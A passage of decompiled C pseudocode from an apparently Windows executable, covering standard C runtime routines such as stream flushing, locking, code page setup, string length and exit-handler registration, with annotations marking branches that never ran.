  int v3;
  int v4;
  int v5;
  unsigned int v6;

  if ((unsigned __int8)(*(int *)(a1 + 12) & 3) != 2 || (*(int *)(a1 + 12) & 0x108) == 0) {
    v1 = 0;
  }
  else {
    v2 = *(int *)a1 - *(int *)(a1 + 8);
    if (v2 < 1) {
      v1 = 0;
    }
    else {
      v3 = *(int *)(a1 + 8);
      v4 = sub_404674(a1);
      v5 = sub_406426(v4, v3, v2);
      if (v5 != v2) {
        // never ran
        *(int *)(a1 + 12) |= 32;
        v1 = -1;
      }
      else {
        v6 = *(_DWORD *)(a1 + 12);
        if ((char)v6 <= -1) {
          // never ran
          *(int *)(a1 + 12) = v6 & 0xfffffffdU;
        }
        v1 = 0;
      }
    }
  }
  *(__int64 *)a1 = *(_DWORD *)(a1 + 8);
  return v1;
}


int __cdecl sub_4042f7(void)
{

  return sub_404300(1);
}


int __cdecl sub_404300(int a1)
{
  int v1;
  int v2;
  int index;
  int v4;
  int v5;
  int v6;
  int v7;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_4043e4(1);
  v1 = 0;
  v2 = 0;
  for (index = 0; dword_414f44 > index; index++) {
    v4 = *(int *)(dword_414f40 + index * 4);
    if (v4 != 0 && (unsigned __int8)(*(_BYTE *)(v4 + 12) & 0x83) != 0) {
      sub_401b61(index, v4);
      v5 = *(int *)(dword_414f40 + index * 4);
      if ((unsigned __int8)(*(_BYTE *)(v5 + 12) & 0x83) != 0) {
        if (a1 != 1) {
          // never ran
          if (a1 == 0 && (unsigned __int8)(*(_BYTE *)(v5 + 12) & 2) != 0) {
            v6 = sub_40424d(v5);
            if (v6 == -1) {
              v2 = -1;
            }
          }
        }
        else {
          v7 = sub_40424d(v5);
          if (v7 != -1) {
            v1++;
          }
        }
      }
      sub_4043a8(index);
    }
  }
  sub_4043db();
  if (a1 == 1) {
    return v1;
  }
  return v2;
}


int __cdecl sub_4043a8(int a1)
{

  return sub_401bcb(a1,*(int *)(dword_414f40 + a1 * 4));
}


int __cdecl sub_4043db(void)
{

  return sub_40454e(1);
}


int __cdecl sub_4043e4(int a1)
{
  int v1;

  if (*(int *)(a1 * 8 + (int)&dword_412450) == 0) {
    v1 = sub_40446c(a1);
    if (v1 == 0) {
      // never ran
      sub_4030bc(17);
    }
  }
  return EnterCriticalSection(*(int *)(a1 * 8 + (int)&dword_412450));
}


int __cdecl sub_40446c(int a1)
{
  int v1;
  int v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (dword_413454 == 0) {
    // never ran
    sub_40394c();
    sub_4039a9(30);
    sub_4030a6(255);
  }
  if (*(int *)(a1 * 8 + (int)&dword_412450) == 0) {
    v1 = sub_4045e3(24);
    if (v1 == 0) {
      v2 = sub_40181c();
      *(int *)v2 = 12;
      return 0;
    }
    sub_4043e4(10);
    if (*(int *)(a1 * 8 + (int)&dword_412450) != 0) {
      // never ran
      sub_404563(v1);
    }
    else {
      sub_403da2(v1, 4000, 0);
      *(int *)(a1 * 8 + (int)&dword_412450) = v1;
    }
    sub_40450c();
  }
  return 1;
}


int __cdecl sub_40450c(void)
{

  return sub_40454e(10);
}


int __cdecl sub_404515(void)
{
  int v1;
  int v2;

  v1 = (int)&dword_412450;
  v2 = (int)&byte_413ca0;
  while (v1 < (int)&byte_412570) {
    if (*(int *)(v1 + 4) == 1) {
      *(int *)v1 = v2;
      sub_403da2(v2, 4000, 0);
      v2 += 24;
    }
    v1 += 8;
  }
  return 1;
}


int __cdecl sub_40454e(int a1)
{

  return LeaveCriticalSection(*(int *)(a1 * 8 + (int)&dword_412450));
}


void __cdecl sub_404563(int a1)
{
  int v1;
  int v2;
  int error_code;
  int v4;

  if (a1 == 0) {
    return;
  }
  v1 = HeapFree(dword_413454, 0, a1);
  if (v1 != 0) {
    return;
  }
  v2 = sub_40181c();
  error_code = GetLastError();
  v4 = sub_40182f(error_code);
  *(int *)v2 = v4;
  return;
}


int __cdecl sub_40459b(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    v2 = sub_401870(a1, a2, 0);
    if (v2 != 0 || dword_413df0 == 0) {
      break;
    }
    sub_4040a9(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_413df0) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_4045e3(int a1)
{
  unsigned int v1;
  int v2;
  int v3;

  v1 = 0;
  while (true) {
    v2 = dword_413df0;
    v3 = sub_406d7a(a1);
    if (v3 != 0 || v2 == 0) {
      break;
    }
    sub_4040a9(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_413df0) {
      return v3;
    }
    if (v1 == -1) {
      return v3;
    }
  }
  return v3;
}


int __cdecl sub_404674(int a1)
{
  int v1;

  if (a1 != 0) {
    return *(int *)(a1 + 16);
  }
  v1 = sub_40181c();
  *(int *)v1 = 22;
  sub_401a47();
  return -1;
}


int __cdecl sub_404698(int a1)
{
  int v1;
  int v2;

  if (a1 != -2) {
    if (a1 >= 0 && dword_413f08 > (unsigned int)a1) {
      return (int)*(char *)(*(int *)((a1 >> 5) * 4 + (int)&dword_413458) + ((a1 & 0x1f) << 6) + 4) & 0x40;
    }
    v1 = sub_40181c();
    *(int *)v1 = 9;
    sub_401a47();
    return 0;
  }
  v2 = sub_40181c();
  *(int *)v2 = 9;
  return 0;
}


int __cdecl sub_4046ec(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;

  _InterlockedExchangeAdd((int *)a1, 1);
  v1 = *(int *)(a1 + 120);
  if (v1 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v1, 1);
  }
  v2 = *(int *)(a1 + 128);
  if (v2 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v2, 1);
  }
  v3 = *(int *)(a1 + 124);
  if (v3 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v3, 1);
  }
  v4 = *(int *)(a1 + 136);
  if (v4 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v4, 1);
  }
  v5 = a1 + 28;
  for (v6 = 6; v6 != 0; v6--) {
    if (*(int *)(v5 - 8) != (int)&byte_412a94) {
      v7 = *(int *)v5;
      if (v7 != 0) {
        // never ran
        _InterlockedExchangeAdd((int *)v7, 1);
      }
    }
    if (*(int *)(v5 - 12) != 0) {
      // never ran
      v8 = *(int *)(v5 - 4);
      if (v8 != 0) {
        _InterlockedExchangeAdd((int *)v8, 1);
      }
    }
    v5 += 16;
  }
  v9 = *(int *)(a1 + 156) + 176;
  _InterlockedExchangeAdd((int *)v9, 1);
  return v9;
}


int __cdecl sub_404a46(void)
{

  if (dword_413f18 != 0) {
    return 0;
  }
  sub_404da3(-3);
  dword_413f18 = 1;
  return 0;
}


int __cdecl sub_404a9e(int code_page)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  LocalFrame frame;

  sub_401ccf(&frame, 0, 0);
  dword_413e0c = 0;
  if (code_page != -2) {
    if (code_page != -3) {
      if (code_page == -4) {
        // never ran
        dword_413e0c = 1;
        code_page = *(int *)(frame.f_0 + 4);
      }
    }
    else {
      dword_413e0c = 1;
      code_page = GetACP();
    }
  }
  else {
    // never ran
    dword_413e0c = 1;
    code_page = GetOEMCP();
  }
  if (frame.f_c == 0) {
    return code_page;
  }
  v1 = frame.f_8 + 112;
  *(int *)v1 &= 0xfffffffdU;
  return code_page;
}


int __cdecl sub_404b6b(int a1)
{
  int v1;
  int v2;
  int v3;
  unsigned int index;
  int v5;
  unsigned int v6;
  int v7;
  unsigned __int8 v8;
  int v9;
  unsigned int index2;
  int v11;
  unsigned int v12;
  unsigned int v13;
  unsigned int index3;
  unsigned __int16 v15;
  int v16;
  int v17;
  unsigned __int16 v18;
  int v19;
  _BYTE var_51C [6];
  _BYTE var_516 [1294];

  v1 = GetCPInfo(*(int *)(a1 + 4), var_51C);
  if (v1 == 0) {
    v2 = a1 + 281;
    v3 = -97 - v2;
    for (index = 0; index < 256; index++) {
      // never ran
      v5 = v2 + (int)index;
      v6 = (unsigned int)v3 + (unsigned int)v5;
      if (v6 < 0xffffffe0U || v6 > 0xfffffff9U) {
        if (v6 > 25) {
          *(_BYTE *)v5 = 0;
          goto LABEL_404cdb;
        }
        v7 = a1 + (int)index + 25;
        *(_BYTE *)v7 |= 32;
        v8 = (unsigned __int8)(index - 32);
      }
      else {
        v9 = a1 + (int)index + 25;
        *(_BYTE *)v9 |= 16;
        v8 = (unsigned __int8)(index + 32);
      }
      *(_BYTE *)v5 = v8;
LABEL_404cdb:
      v2 = a1 + 281;
    }
    return v3;
  }
  for (index2 = 0; index2 < 256; index2++) {
    *(_BYTE *)((int)var_516 + index2 + 1038) = (unsigned __int8)index2;
  }
  *(_BYTE *)((int)var_516 + 0x40e) = ' ';
  for (v11 = (int)var_516; *(_BYTE *)v11 != 0; v11 += 2) {
    // never ran
    v12 = *(_BYTE *)(v11 + 1);
    for (v13 = *(_BYTE *)v11; v13 <= v12 && v13 < 256; v13++) {
      *(_BYTE *)((int)var_516 + v13 + 1038) = ' ';
    }
  }
  sub_4076fa(0, 1,(int)var_516 + 0x40e, 256,(int)var_516 + 0xe,*(int *)(a1 + 4), 0);
  sub_40759e(0,*(int *)(a1 + 540), 256,(int)var_516 + 0x40e, 256,(int)var_516 + 0x30e, 256,*(int *)(a1 + 4), 0);
  sub_40759e(0,*(int *)(a1 + 540), 512,(int)var_516 + 0x40e, 256,(int)var_516 + 0x20e, 256,*(int *)(a1 + 4), 0);
  for (index3 = 0; index3 < 256; index3++) {
    if ((unsigned __int16)(*(_WORD *)((int)var_516 + index3 * 2 + 14) & 1) == 0) {
      v15 = *(_WORD *)((int)var_516 + index3 * 2 + 14);
      v16 = v15;
      if ((unsigned __int16)(v15 & 2) == 0) {
        *(_BYTE *)(a1 + index3 + 281) = 0;
        goto LABEL_404c8c;
      }
      v17 = a1 + (int)index3 + 25;
      *(_BYTE *)v17 |= 32;
      v16 = (unsigned int)v16 & 0xffffff00U | (unsigned int)*(_BYTE *)((int)var_516 + index3 + 526);
    }
    else {
      v18 = *(_WORD *)((int)var_516 + index3 * 2 + 14);
      v19 = a1 + (int)index3 + 25;
      *(_BYTE *)v19 |= 16;
      v16 = (unsigned int)v18 & 0xffffff00U | (unsigned int)*(_BYTE *)((int)var_516 + index3 + 782);
    }
    *(_BYTE *)(a1 + index3 + 281) = (unsigned __int8)v16;
LABEL_404c8c:
    ;
  }
  return v16;
}


int __cdecl sub_404cfd(void)
{
  int v1;
  int v2;
  int v3;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_402ea3();
  if ((*(int *)(v1 + 112) & dword_412cb8) == 0 || *(int *)(v1 + 108) == 0) {
    sub_4043e4(13);
    v2 = *(int *)(v1 + 104);
    if (v2 != dword_41299c) {
      // never ran
      if (v2 != 0) {
        v3 = _InterlockedExchangeAdd((int *)v2,-1);
        if (v3 - 1 == 0 && v2 != (int)&byte_412778) {
          sub_404563(v2);
        }
      }
      *(int *)(v1 + 104) = dword_41299c;
      v2 = dword_41299c;
      _InterlockedExchangeAdd((int *)v2, 1);
    }
    sub_404d9a();
  }
  else {
    // never ran
    v2 = *(int *)(v1 + 104);
  }
  if (v2 != 0) {
    return v2;
  }
  sub_4030bc(32);
  return v2;
}


int __cdecl sub_404d9a(void)
{

  return sub_40454e(13);
}


int __cdecl sub_404da3(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int index;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_402ea3();
  sub_404cfd();
  v2 = *(int *)(v1 + 104);
  v3 = sub_404a9e(a1);
  if (v3 == *(int *)(v2 + 4)) {
    return 0;
  }
  v4 = sub_4045e3(544);
  if (v4 == 0) {
    return -1;
  }
  rep_movsd(v4,*(int *)(v1 + 104), 544);
  *(int *)v4 = 0;
  v5 = sub_404f4b(v3, v4);
  if (v5 != 0) {
    if (v5 != -1) {
      return v5;
    }
    if (v4 != (int)&byte_412778) {
      // never ran
      sub_404563(v4);
    }
    v6 = sub_40181c();
    *(int *)v6 = 22;
    return v5;
  }
  v7 = *(int *)(v1 + 104);
  v8 = _InterlockedExchangeAdd((int *)v7,-1);
  if (v8 - 1 == 0) {
    v9 = *(int *)(v1 + 104);
    if (v9 != (int)&byte_412778) {
      // never ran
      sub_404563(v9);
    }
  }
  *(int *)(v1 + 104) = v4;
  _InterlockedExchangeAdd((int *)v4, 1);
  if ((unsigned __int8)(*(_BYTE *)(v1 + 112) & 2) != 0 || (unsigned __int8)((*(_BYTE *)&dword_412cb8) & 1) != 0) {
    return v5;
  }
  sub_4043e4(13);
  dword_413df4 = *(int *)(v4 + 4);
  dword_413df8 = *(int *)(v4 + 8);
  dword_413e08 = *(int *)(v4 + 540);
  for (index = 0; index <= 4; index++) {
    v11 = index * 2;
    *(_WORD *)(v11 + (int)&word_413dfc) = *(_WORD *)(v4 + v11 + 12);
  }
  for (v12 = 0; v12 <= 256; v12++) {
    *(_BYTE *)(v12 + (int)&byte_412570) = *(_BYTE *)(v12 + v4 + 24);
  }
  for (v13 = 0; v13 <= 255; v13++) {
    *(_BYTE *)(v13 + (int)&byte_412678) = *(_BYTE *)(v13 + v4 + 281);
  }
  v14 = dword_41299c;
  v15 = _InterlockedExchangeAdd((int *)v14,-1);
  if (v15 - 1 == 0) {
    // never ran
    v16 = dword_41299c;
    if (v16 != (int)&byte_412778) {
      sub_404563(v16);
    }
  }
  dword_41299c = v4;
  _InterlockedExchangeAdd((int *)v4, 1);
  sub_404f15();
  return v5;
}


int __cdecl sub_404f15(void)
{

  return sub_40454e(13);
}


int __cdecl sub_404f4b(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  unsigned int v5;
  int v6;
  unsigned int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  unsigned __int8 v18;
  unsigned int v19;
  unsigned int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  int var_1C;
  _BYTE var_16 [14];

  v1 = sub_404a9e(a1);
  if (v1 != 0) {
    v2 = 0;
    v3 = 0;
    while (v2 < 240) {
      if (*(int *)(v2 + (int)&byte_4129a0) == v1) {
        // never ran
        sub_404120(a2 + 24, 0, 257);
        v4 = v3 * 48;
        for (v5 = 0; v5 < 4; v5++) {
          v6 = v4 + (int)v5 * 8 + (int)&unk_4129b0;
          if (*(_BYTE *)v6 != 0) {
            while (*(_BYTE *)v6 != 0 && *(_BYTE *)(v6 + 1) != 0) {
              v7 = *(_BYTE *)v6;
              while (true) {
                if (v7 > *(_BYTE *)(v6 + 1) || v7 >= 256) {
                  v6 += 2;
                  break;
                }
                v8 = a2 + (int)v7 + 25;
                *(_BYTE *)v8 |= *(_BYTE *)(v5 + (int)&byte_412998);
                v7++;
              }
            }
          }
        }
        *(int *)(a2 + 4) = v1;
        *(int *)(a2 + 8) = 1;
        v9 = sub_404a64(v1);
        *(int *)(a2 + 540) = v9;
        v10 = v4 + (int)&unk_4129a4;
        v11 = a2 + 12;
        v12 = 6;
        while (true) {
          if (v12 == 0) {
            sub_404b6b(a2);
            v13 = 0;
            return v13;
          }
          *(_WORD *)v11 = *(_WORD *)v10;
          v10 += 2;
          v11 += 2;
          v12--;
        }
      }
      else {
        v2 += 48;
        v3++;
      }
    }
    if (v1 != 65000 && v1 != 65001) {
      v14 = IsValidCodePage((unsigned int)(unsigned __int16)v1);
      if (v14 != 0) {
        v15 = GetCPInfo(v1,&var_1C);
        if (v15 != 0) {
          sub_404120(a2 + 24, 0, 257);
          *(int *)(a2 + 4) = v1;
          *(int *)(a2 + 540) = 0;
          v16 = var_1C;
          if (v16 == 0 || v16 == 1) {
            *(int *)(a2 + 8) = 0;
          }
          else {
            // never ran
            v17 = (int)var_16;
            while (*(_BYTE *)v17 != 0) {
              v18 = *(_BYTE *)(v17 + 1);
              if (v18 == 0) {
                break;
              }
              v19 = v18;
              v20 = *(_BYTE *)v17;
              while (true) {
                if (v20 > v19) {
                  v17 += 2;
                  break;
                }
                v21 = a2 + (int)v20 + 25;
                *(_BYTE *)v21 |= 4;
                v20++;
              }
            }
            v22 = a2 + 26;
            v23 = 254;
            while (true) {
              if (v23 == 0) {
                v24 = sub_404a64(*(int *)(a2 + 4));
                *(int *)(a2 + 540) = v24;
                *(int *)(a2 + 8) = 1;
                break;
              }
              *(_BYTE *)v22 |= 8;
              v22++;
              v23--;
            }
          }
          *(int *)(a2 + 12) = 0;
          *(int *)(a2 + 16) = 0;
          *(int *)(a2 + 20) = 0;
          sub_404b6b(a2);
          v13 = 0;
          return v13;
        }
        if (dword_413e0c != 0) {
          // never ran
          sub_404b0c(a2);
          v13 = 0;
          return v13;
        }
      }
    }
    v13 = -1;
    return v13;
  }
  sub_404b0c(a2);
  return 0;
}


int __cdecl sub_405136(unsigned __int8 a1, int a2)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  unsigned __int16 v1;
  int v2;
  LocalFrame frame;

  sub_401ccf(&frame, 0, a2);
  v1 = *(_WORD *)(*(int *)(frame.f_0 + 144) + (unsigned int)a1 * 2);
  if (frame.f_c == 0) {
    return (unsigned __int16)(v1 & 0x8000);
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return (unsigned __int16)(v1 & 0x8000);
}


int __cdecl sub_405190(unsigned int a1)
{
  unsigned int v1;
  int v2;
  unsigned int v3;
  unsigned int v4;

  v1 = a1;
  if ((a1 & 3) != 0) {
    while ((v1 & 3) != 0) {
      v2 = (int)v1 + 1;
      if (*(_BYTE *)v1 == 0) {
        return v2 - 1 - a1;
      }
      v1 = v2;
    }
  }
  while (true) {
    v3 = *(_DWORD *)v1;
    v2 = (int)v1 + 4;
    if (((v3 ^ v3 + 0x7efefeff) & 0x81010100U) == -0x7efeff00) {
      v1 = v2;
    }
    else {
      v4 = *(_DWORD *)v1;
      if ((unsigned __int8)v4 == 0) {
        return v1 - a1;
      }
      if ((unsigned __int8)(v4 >> 8) == 0) {
        return v1 + 1 - a1;
      }
      if ((v4 & 0xff0000) == 0) {
        return v1 + 2 - a1;
      }
      v1 = v2;
      if ((v4 & 0xff000000U) == 0) {
        break;
      }
    }
  }
  return v2 - 1 - a1;
}


int __cdecl sub_40521b(int a1, int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  unsigned int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  __int64 v12;
  int v13;
  int v14;
  _BYTE auStack_res4 [8];

  *(int *)auStack_res4 = a1;
  *(int *)((int)auStack_res4 + 4) = a2;
  v1 = sub_404674(a2);
  v2 = *(_DWORD *)(a2 + 12);
  if ((unsigned __int8)(v2 & 0x82) != 0) {
    if ((v2 & 0x40) == 0) {
      if ((v2 & 1) != 0) {
        // never ran
        *(int *)(a2 + 4) = 0;
        if ((v2 & 0x10) == 0) {
          *(int *)(a2 + 12) = v2 | 0x20;
          v3 = -1;
          return v3;
        }
        *(int *)a2 = *(int *)(a2 + 8);
        *(int *)(a2 + 12) = v2 & 0xfffffffeU;
      }
      v4 = *(_DWORD *)(a2 + 12);
      *(int *)(a2 + 4) = 0;
      *(int *)(a2 + 12) = v4 & 0xffffffefU | 2;
      if ((v4 & 0x10c) == 0) {
        v5 = sub_401b1c();
        if (a2 != v5 + 32) {
          // never ran
          v6 = sub_401b1c();
          if (a2 != v6 + 64) {
            goto LABEL_4052b1;
          }
        }
        v7 = sub_404698(v1);
        if (v7 != 0) {
          goto LABEL_4052b8;
        }
LABEL_4052b1:
        sub_4078a9(a2);
      }
LABEL_4052b8:
      if ((*(int *)(a2 + 12) & 0x108) == 0) {
        // never ran
        *(int *)((int)auStack_res4 + 4) = 1;
        v8 = sub_406426(v1, auStack_res4, 1);
      }
      else {
        v9 = *(int *)(a2 + 8);
        v10 = *(int *)a2 - v9;
        *(int *)((int)auStack_res4 + 4) = v10;
        *(int *)a2 = v9 + 1;
        *(int *)(a2 + 4) = *(int *)(a2 + 24) - 1;
        if (v10 < 1) {
          if (v1 == -1 || v1 == -2) {
            // never ran
            v11 = (int)&byte_412408;
          }
          else {
            v11 = ((v1 & 0x1f) << 6) + *(int *)((v1 >> 5) * 4 + (int)&dword_413458);
          }
          if ((unsigned __int8)(*(_BYTE *)(v11 + 4) & 0x20) != 0) {
            // never ran
            v12 = sub_40773a(v1, 0, 0, 2);
            if (((int)v12 & (int)((unsigned __int64)v12 >> 32)) == -1) {
              *(int *)(a2 + 12) |= 32;
              v3 = -1;
              return v3;
            }
          }
          v8 = 0;
        }
        else {
          // never ran
          v8 = sub_406426(v1, v9, v10);
        }
        *(_BYTE *)*(int *)(a2 + 8) = *(_BYTE *)auStack_res4;
      }
      if (v8 == *(int *)((int)auStack_res4 + 4)) {
        v3 = (unsigned __int8)*(int *)auStack_res4;
        return v3;
      }
      *(int *)(a2 + 12) |= 32;
      v3 = -1;
      return v3;
    }
    v13 = sub_40181c();
    *(int *)v13 = 34;
  }
  else {
    // never ran
    v14 = sub_40181c();
    *(int *)v14 = 9;
  }
  *(int *)(a2 + 12) |= 32;
  return -1;
}


int __cdecl sub_405545(void)
{
  unsigned int v1;
  int v2;

  for (v1 = 0; v1 < 40; v1 += 4) {
    v2 = EncodePointer(*(int *)(v1 + (int)&dword_412cbc));
    *(int *)(v1 + (int)&dword_412cbc) = v2;
  }
  return v2;
}


__int64 __cdecl sub_405570(int a1, unsigned int a2)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  unsigned int count;
  int v5;
  unsigned int index;
  int v7;
  unsigned int v8;

  v1 = *(int *)(a1 + 60);
  v2 = v1 + a1;
  v3 = *(_WORD *)(v2 + 20);
  count = *(_WORD *)(v2 + 6);
  v5 = v3 + v1 + a1;
  for (index = 0; index < count; index++) {
    v7 = v5 + (int)index * 40;
    v8 = *(_DWORD *)(v7 + 36);
    if (a2 >= v8 && *(_DWORD *)(v7 + 32) + v8 > a2) {
      return CONCAT44(index,(unsigned int)v7 + 24);
    }
  }
  return CONCAT44(index, 0);
}


int __cdecl sub_4055c0(int a1)
{
  int v1;
  __int64 v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_405680(4194304);
  if (v1 == 0) {
    // never ran
    return 0;
  }
  v2 = sub_405570(4194304, a1 - 4194304);
  if ((int)v2 == 0) {
    // never ran
    return 0;
  }
  return *(int *)((int)v2 + 36) > -1;
}


int __cdecl sub_405680(int a1)
{
  int v1;

  if (*(_WORD *)a1 != 23117) {
    // never ran
    return 0;
  }
  v1 = *(int *)(a1 + 60) + a1;
  if (*(int *)v1 != 17744) {
    return 0;
  }
  return *(_WORD *)(v1 + 24) == 267;
}


int __cdecl sub_405846(void)
{
  int v1;

  v1 = EncodePointer(sub_405812);
  dword_413e10 = v1;
  return v1;
}


int __cdecl sub_405886(int a1)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  sub_40321e();
  v1 = sub_4058ca(a1);
  sub_4058c4();
  return v1;
}


int __cdecl sub_4058c4(void)
{

  return sub_403227();
}


int __cdecl sub_4058ca(int a1)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  int v7;
  unsigned int v8;
  int v9;
  int v10;
  int v11;

  v1 = DecodePointer(dword_413f14);
  v2 = DecodePointer(dword_413f10);
  if (v2 >= v1) {
    v3 = v2 - v1;
    if (v3 <= 0xfffffffbU) {
      v4 = sub_407a7a(v1);
      if (v3 + 4 > v4) {
        if (v4 > 2047) {
          // never ran
          v5 = 2048;
        }
        else {
          v5 = v4;
        }
        v6 = (unsigned int)v5 + v4;
        if (v6 >= v4) {
          // never ran
          v7 = sub_40462a(v1, v6);
          if (v7 != 0) {
            goto LABEL_405948;
          }
        }
        v8 = v4 + 16;
        if (v8 < v4) {
          return 0;
        }
        v7 = sub_40462a(v1, v8);
        if (v7 == 0) {
          return 0;
        }
LABEL_405948:
        v9 = EncodePointer(v7);
        dword_413f14 = v9;
        v2 = v7 + ((int)v3 >> 2) * 4;
      }
      v10 = EncodePointer(a1);
      *(int *)v2 = v10;
      v11 = EncodePointer(v2 + 4);
      dword_413f10 = v11;
      return a1;
    }
  }
  return 0;
}


int __cdecl sub_405982(int a1)
{

  return (unsigned int)(sub_405886(a1) != 0) - 1;
}


int __cdecl sub_405997(int a1)
{

  dword_413e14 = a1;
  return a1;
}


int __cdecl sub_4059b1(int a1)
{

  dword_413e18 = a1;
  dword_413e1c = a1;
  dword_413e20 = a1;
  dword_413e24 = a1;
  return a1;
}


int __cdecl sub_405bc2(int a1)
{

  dword_413e2c = a1;
  return a1;
}


int __cdecl sub_405bcf(int a1, unsigned __int8 a2, unsigned int a3, unsigned __int8 a4)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int16 v2;
  int v3;
  LocalFrame frame;

  sub_401ccf(&frame, 0, a1);
  if ((unsigned __int8)(*(_BYTE *)(frame.f_4 + (unsigned int)a2 + 25) & a4) == 0) {
    if (a3 == 0) {
      v1 = 0;
      goto LABEL_405c15;
    }
    v2 = *(_WORD *)(*(int *)(frame.f_0 + 144) + (unsigned int)a2 * 2);
    if ((v2 & a3) == 0) {
      v1 = 0;
      goto LABEL_405c15;
    }
  }
  v1 = 1;
LABEL_405c15:
  if (frame.f_c == 0) {
    return v1;
  }
  v3 = frame.f_8 + 112;
  *(int *)v3 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_405c29(int a1)
{

  return sub_405bcf(0, a1, 0, 4);
}


int __cdecl sub_405c3f(int a1, int a2, int a3)
{
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;

  if (a1 != 0 && a2 != 0) {
    if (a3 != 0) {
      v1 = a1 - a3;
      while (a2 != 0) {
        v2 = *(_BYTE *)a3;
        *(_BYTE *)(v1 + a3) = v2;
        if (v2 == 0) {
          break;
        }
        a3++;
        a2--;
      }
      if (a2 != 0) {
        return 0;
      }
      *(_BYTE *)a1 = 0;
      v3 = sub_40181c();
      v4 = 34;
      *(int *)v3 = v4;
      sub_401a47();
      return (unsigned __int8)v4;
    }
    *(_BYTE *)a1 = 0;
  }
  v3 = sub_40181c();
  v4 = 22;
  *(int *)v3 = v4;
  sub_401a47();
  return (unsigned __int8)v4;
}


int __cdecl sub_406426(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  // right only while nothing it calls raises an exception: what it does then is not written
  if (a1 != -2) {
    if (a1 < 0 || dword_413f08 <= (unsigned int)a1) {
      // never ran
      v1 = sub_4017e8();
      *(int *)v1 = 0;
    }
    else {
      v2 = a1 >> 5;
      v3 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(*(int *)(v2 * 4 + (int)&dword_413458) + v3 + 4) & 1) != 0) {
        sub_4083c9(a1);
        if ((unsigned __int8)(*(_BYTE *)(*(int *)(v2 * 4 + (int)&dword_413458) + v3 + 4) & 1) == 0) {
          // never ran
          v4 = sub_40181c();
          *(int *)v4 = 9;
          v5 = sub_4017e8();
          *(int *)v5 = 0;
          v6 = -1;
        }
        else {
          v6 = sub_406515(a1, a2, a3);
        }
        sub_4064ed(a1);
        return v6;
      }
      v7 = sub_4017e8();
      *(int *)v7 = 0;
    }
    v8 = sub_40181c();
    *(int *)v8 = 9;
    sub_401a47();
  }
  else {
    // never ran
    v9 = sub_4017e8();
    *(int *)v9 = 0;
    v10 = sub_40181c();
    *(int *)v10 = 9;
  }
  return -1;
}


int __cdecl sub_4064ed(int a1)
{

  return sub_408544(a1);
}


int __cdecl sub_406515(unsigned int a1, int a2, unsigned int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int code_page;
  int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;
  unsigned __int16 v19;
  int v20;
  int v21;
  int v22;
  char v23;
  int v24;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int v30;
  int error_code;
  int v32;
  int v33;
  int v34;
  int v35;
  int v36;
  int v37;
  int v38;
  int v39;
  int v40;
  int v41;
  int v42;
  int v43;
  int v44;
  int v45;
  int v46;
  unsigned int v47;
  unsigned int v48;
  int v49;
  int v50;
  unsigned int v51;
  unsigned __int16 v52;
  int v53;
  int length;
  int v55;
  int v56;
  int v57;
  int v58;
  int v59;
  unsigned int v60;
  int v61;
  unsigned int v62;
  unsigned __int16 v63;
  int v64;
  int v65;
  int v66;
  int v67;
  unsigned int v68;
  int v69;
  unsigned __int8 v70;
  int v71;
  unsigned int v72;
  int v73;
  int v74;
  int v75;
  int v76;
  int v77;
  int v78;
  int v79;
  int v80;
  int v81;
  int v82;
  int v83;
  _BYTE var_1B20 [6936];

  *(int *)((int)var_1B20 + 0x60) = 0;
  *(_DWORD *)((int)var_1B20 + 0x54) = a1;
  *(int *)((int)var_1B20 + 0x4c) = a2;
  *(int *)((int)var_1B20 + 0x5c) = 0;
  if (a3 == 0) {
    return 0;
  }
  if (a2 != 0) {
    v1 = (int)a1 >> 5;
    v2 = ((int)a1 & 0x1f) << 6;
    *(int *)((int)var_1B20 + 0x44) = v1;
    v3 = *(int *)(v1 * 4 + (int)&dword_413458);
